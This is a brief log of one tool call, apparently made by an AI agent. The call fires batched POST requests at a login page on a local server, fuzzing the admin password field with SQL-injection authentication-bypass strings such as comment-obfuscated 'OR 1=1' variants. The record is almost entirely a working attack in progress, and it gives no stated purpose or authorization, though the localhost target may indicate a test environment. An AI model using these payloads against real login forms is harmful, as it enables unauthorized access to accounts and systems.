# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"form":{"password":"{{params(pw)}}","username":"admin"},"fuzztag":true,"max-requests":5,"method":"POST","url":"http://127.0.0.1:8080/login.php","variables":{"pw":["'/**/OR/**/1=1#","x","anything","x'/**/OR/**/1=1#","'/**/OR/**/'1'='1"]}},"identifier":"login_bypass_batch2"}
```

